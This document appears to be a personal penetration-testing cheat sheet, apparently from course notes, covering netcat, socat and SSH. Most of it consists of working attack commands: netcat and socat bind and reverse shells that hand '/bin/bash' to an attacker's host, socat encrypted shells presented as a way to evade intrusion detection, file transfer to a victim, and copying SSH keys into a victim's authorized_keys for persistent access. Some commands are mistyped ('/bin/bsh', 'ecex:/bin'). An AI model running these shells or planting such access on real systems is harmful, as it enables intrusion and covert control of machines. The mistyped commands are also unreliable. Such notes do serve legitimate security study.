 ## Services 
 ```bash
 ## SSH so obviious :)
 unable to negotiate with IP :no matching host key type found. Their offer: ssh-rsa,ssh-dss
#Solution
-oHostKeyAlgorithms=+ssh-dss

 ## nc
 nc -nvlp 8080
 nc -nv 129.0.0.1 8080
 ## socat 
socat TCP4-LISTEN:8080 STDOUT         #Listening 
socat - TCP4:IP:8080  

 ```
 
 if its blind shell we can do something idk what like tcp dumbing
  - by utilizing -e command we can execute and bind cmd.exe for a local port 
  `COMMAND: python3 -c 'import pty; pty.spawn("/bin/bash")'`
### Transferring files
- To send file from Kali to Windows
``` bash
 nc -nlvp 4444 > incoming.exe           #reciver
 nc -nv 10.11.0.22 4444 < /usr/share/windows-resources/binaries/wget.exe  # sender
	  
## --------  SCP	---  
scp localfile.txt user@1.1.1.11:/path/tostore/

scp user@1.1.1.11:/path/tofile/  store.txt

scp user1@host1:/path/tofile user2@host2:/path/to/destination/
# -- Socat--
socat  TCP4-LISTEN:4444,fork file:socat.txt 
socat  TCP4:IP:4444,file:recived.txt,create
	  
```

### Reversed and Bind Shells 
```bash
# Bind Shell
nc -nvlp 4444 -e /bin/bash
# Reversed Shell     victim 
nc 192.168.1.8 4444 -e /bin/bsh

# bind shell -----socat
socat -d -d TCP-LISTEN:443,fork ecex:/bin    #Victim
socat -d -d TCP:1.1.1.1:443                  #Attacker

# Reverse Shell 
socat -d -d TCP4-LISTEN:443 stdout           #Attacker
socat -d -d TCP4-LISTEN:443,reuseaddr FILE:`tty`,raw,echo=0  

socat -d -d TCP4:1.1.1.1:443,fork exec:/bin/bash #Victim
socat TCP4:IP:443 EXEC:/bin/bash,pty,stderr,setsid,sigint,sane

```

## Tunneling #tunneling
- ssh local port forwarding 
```bash
#local port for
sudo ssh -L 127.0.0.1:80:$IP:80 dojo@192.168.1.102
#remote Port For 
sudo ssh -R 8080:127.0.0.1:80 moz@192.168.1.1 #port to forward - port will forward  ---Victum
#Dynamic
```

## Socat #socat
### Operations

| Option/Keyword     | Description                                                     | Example Context          |
| :----------------- | :-------------------------------------------------------------- | :----------------------- |
| `-`                | Standard I/O (stdin/stdout)                                     | `socat - ...`            |
| `-d`               | Increase verbosity (use multiple for more detail)               | `socat -d -d ...`        |
| `TCP4-LISTEN:PORT` | Listening                                                       | `TCP-LISTEN:8080`        |
| `TCP4:IP:PORT`     | Connect To a server                                             | `TCP:10.11.0.4:443`      |
| `FILE:FILENAME`    | Use a file as input/output (create)                             | `file:secret.txt,create` |
| `EXEC:COMMAND`     | Execute a program/shell                                         | `exec:/bin/bash`         |
| `fork`             | Fork a new process for each incoming connection (with `LISTEN`) | `TCP-LISTEN:443,fork`    |
| `OPENSSL:IP:PORT`  | Encrypted SSL/TLS connection                                    | `OPENSSL:10.11.0.4:443`  |
| `cert=FILE.pem`    | Specify certificate for SSL/TLS listener                        | `cert=bind_shell.pem`    |
| `verify=0`         | Disable SSL/TLS certificate verification                        | `OPENSSL:...,verify=0`   |
| `stdout`           | Redirect output to standard output                              | `TCP4-LISTEN:443 stdout` |
| `reuseaddr`        | 2 min no                                                        |                          |


### Socat Encrypted Blind Shell
Secure Socket Layer85 certificates. with it we will evade Intrusion Detection System(IDS).
 To continue we will use Openssl application 
  to create self-signed certificate using :

  ### 1- IDS Evasion
```shell
kali:~$ openssl req -newkey rsa:2048 -nodes -keyout bind.key -x509 -days 365 -out bind.crt
Generating a 2048 bit RSA private key

#Merge them for socat
cat bind.key bind.crt > bind.pem
```
- **req :**  new certificate signing request
- **newkey :**: generate the key
- **rsa:2048 :** use RSA  with a 2,048-bit  length.
- **nodes :** store the private key without passphrase protection
- **keyout :** save the key to a file
- **x509 :** output a self-signed certificate instead of a certificate request
- **days :** set a time
- **out :** save the certificate to a file

### 2- Connection
- Initiating the Listener 
  **Check if we need to send the encrypted file to our host to connect or no**
  ```shell
  #Initiating the listener  ----send to VIC----
socat OPENSSL-LISTEN:443,cert=bind.pem,verify=0,fork EXEC:/bin/bash
  #ATT
socat - OPENSSL:10.11.0.4:443,verify=0
	
# Option B: Encrypted Reverse Shell (Attacker Listens)
# Attacker (Has .pem):
socat OPENSSL-LISTEN:443,cert=bind.pem,verify=0 FILE:`tty`,raw,echo=0

# Victim:
socat OPENSSL:<KALI_IP>:443,verify=0 EXEC:/bin/bash

```



### ssh `log in without pass`
```bash
#generating the key 
ssh-keygen -t rsa -b 4096 -C "Demonic"
ssh-keygen -t ed25519 -C "kali-laptop"  # for ed tybe

ssh-copy-id -i ~/.ssh/id_rsa.pub -p 8022 u0_a59@10.164.114.234
ssh-copy-id -i ~/.ssh/id_ed25519.pub -p 8022 user@IP  
# Manula install copy id_rsa.pup into vic: ~/.ssh/authorized_keays
# 
ssh -t user@remote_host "top"
```